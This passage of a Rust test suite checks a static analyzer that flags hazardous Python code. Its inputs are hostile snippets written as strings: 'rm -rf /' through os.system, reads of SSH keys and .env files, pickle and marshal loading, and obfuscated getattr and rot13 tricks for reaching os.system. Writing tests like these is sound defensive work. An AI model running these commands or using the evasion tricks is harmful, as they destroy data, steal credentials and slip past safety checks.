        let y2 = analyze_python_source("import os\ngetattr(obj, 'missing', os.remove)('/tmp/x')");
        assert!(y2.reasons.contains(&reason::FILE_DELETE), "{y2:?}");
        let y2b =
            analyze_python_source("import os\nf = getattr(obj, 'missing', os.remove)\nf('/tmp/x')");
        assert!(y2b.reasons.contains(&reason::FILE_DELETE), "{y2b:?}");
        // Y-03: direct function-value alias.
        let y3 = analyze_python_source("import os\ndel_fn = os.unlink\ndel_fn('/tmp/x')");
        assert!(y3.reasons.contains(&reason::FILE_DELETE), "{y3:?}");
        // Y-05: keyword_value must check name == "mode" so encoding="w" doesn't hide credential read.
        let y5 = analyze_python_source("open('.env', encoding='w').read()");
        assert!(y5.reasons.contains(&reason::CREDENTIAL_READ), "{y5:?}");
        assert!(!y5.reasons.contains(&reason::FILE_WRITE), "{y5:?}");
        // Y-06: os.open credential read (O_RDONLY) vs write-only (O_WRONLY).
        let y6 = analyze_python_source("import os\nfd = os.open('.env', os.O_RDONLY)");
        assert!(y6.reasons.contains(&reason::CREDENTIAL_READ), "{y6:?}");
        // Y-07: requests.request / httpx.request transmit.
        let y7a = analyze_python_source("import requests\nrequests.request('POST', url, data=p)");
        assert!(y7a.reasons.contains(&reason::NETWORK_TRANSMIT), "{y7a:?}");
        let y7b = analyze_python_source("import httpx\nhttpx.request('PUT', url, content=p)");
        assert!(y7b.reasons.contains(&reason::NETWORK_TRANSMIT), "{y7b:?}");
        // Y-08: range(1e9, 0, -1) and 1e9 * "x".
        let y8a = analyze_python_source("for i in range(1e9, 0, -1): pass");
        assert!(
            y8a.reasons.contains(&reason::RESOURCE_EXHAUSTION),
            "{y8a:?}"
        );
        let y8b = analyze_python_source("buf = 1e9 * 'x'");
        assert!(
            y8b.reasons.contains(&reason::RESOURCE_EXHAUSTION),
            "{y8b:?}"
        );
    }

    #[test]
    fn h28_01_later_benign_assignments_do_not_clobber_earlier_hazards() {
        // Alias clobbering: `run = os.system; run("rm -rf /"); run = str.lower`
        let alias_clobber =
            analyze_python_source("import os\nrun = os.system\nrun('rm -rf /')\nrun = str.lower");
        assert!(
            has(&alias_clobber, reason::PROTECTED_SUBPROCESS_DELETE),
            "H28-01 alias clobbering must not hide protected delete: {alias_clobber:?}"
        );

        // Builtin clobbering: `open('~/.ssh/id_rsa').read(); open = os.path.basename`
        let builtin_clobber = analyze_python_source(
            "import os\nopen('~/.ssh/id_rsa').read()\nopen = os.path.basename",
        );
        assert!(
            has(&builtin_clobber, reason::CREDENTIAL_READ),
            "H28-01 builtin clobbering must not hide credential read: {builtin_clobber:?}"
        );

        // Constant clobbering: `p = '~/.ssh/id_rsa'; open(p).read(); p = 'readme.txt'`
        let const_clobber =
            analyze_python_source("p = '~/.ssh/id_rsa'\nopen(p).read()\np = 'readme.txt'");
        assert!(
            has(&const_clobber, reason::CREDENTIAL_READ),
            "H28-01 constant clobbering must not hide credential read: {const_clobber:?}"
        );

        // Write mode clobbering: `m = 'w'; open('/tmp/out', m); m = 'r'`
        let mode_clobber = analyze_python_source("m = 'w'\nopen('/tmp/out', m)\nm = 'r'");
        assert!(
            has(&mode_clobber, reason::FILE_WRITE),
            "H28-01 mode clobbering must not hide file write: {mode_clobber:?}"
        );

        // Subprocess command constant clobbering
        let cmd_clobber = analyze_python_source(
            "import os\ncmd = 'rm -rf /etc/modelwarden'\nos.system(cmd)\ncmd = 'echo ok'",
        );
        assert!(
            has(&cmd_clobber, reason::PROTECTED_SUBPROCESS_DELETE),
            "H28-01 command clobbering must not hide subprocess delete: {cmd_clobber:?}"
        );
    }

    #[test]
    fn h28_02_dynamic_code_apis_and_unresolved_getattr_or_import_are_caught() {
        for source in [
            "import builtins\nbuiltins.__import__('os')",
            "__import__('o' + 's')",
            "import importlib\nimportlib.import_module('o' + 's')",
            "import ctypes\nctypes.WinDLL('kernel32.dll')",
            "import ctypes\nctypes.OleDLL('ole32.dll')",
            "import ctypes\nctypes.cdll.LoadLibrary('libc.so.6')",
            "import ctypes\nctypes.windll.kernel32.WinExec('calc')",
            "from importlib.machinery import ExtensionFileLoader\nExtensionFileLoader('m', '/tmp/m.so')",
            "import marshal\nmarshal.loads(payload)",
            "import pickle\npickle.loads(payload)",
            "import types\ntypes.FunctionType(code, {})",
            "import types\ntypes.CodeType(0, 0, 0, 0, 0, 0, b'', (), (), (), '', '', 0, b'')",
            "import operator\noperator.attrgetter('system')(os)",
            "import operator\noperator.methodcaller('system', 'id')(os)",
            "getattr(__builtins__, 'eval')('1+1')",
        ] {
            let report = analyze_python_source(source);
            assert!(
                has(&report, reason::DYNAMIC_CODE),
                "H28-02 expected DYNAMIC_CODE for {source:?}, got {report:?}"
            );
        }

        for unresolved in [
            "__import__(mod_name)",
            "import builtins\nbuiltins.__import__(mod_name)",
            "import importlib\nimportlib.import_module(mod_name)",
            "import sys\ngetattr(sys.modules['os'], 'system')('id')",
            "getattr(globals()['__builtins__'], 'exec')('id')",
            "import os\ngetattr(vars(os), 'get')('system')",
            "import os\ngetattr(os.__dict__, 'get')('system')",
            "import os, codecs\ngetattr(os, codecs.decode('flfgrz', 'rot_13'))('id')",
            "import os\ngetattr(os, b'system'.decode())('id')",
            "import os\ngetattr(os, ''.join(['s', 'y', 's', 't', 'e', 'm']))('id')",
        ] {
            let report = analyze_python_source(unresolved);
            assert_eq!(
                report.status,
                PythonAnalysisStatus::Incomplete,
                "H28-02 expected Incomplete for unresolved {unresolved:?}, got {report:?}"
            );
            assert!(
                has(&report, reason::CONSTANT_INDIRECTION),
                "H28-02 expected CONSTANT_INDIRECTION for unresolved {unresolved:?}, got {report:?}"
            );
        }

        // Preserve existing safe controls: plain literal __import__('os') and importlib.import_module('json')
        let safe_import = analyze_python_source(
            "import importlib\nprint(importlib.import_module('json').dumps({}))",
        );
        assert_eq!(
            safe_import.status,
            PythonAnalysisStatus::Safe,
            "{safe_import:?}"
        );
    }
}
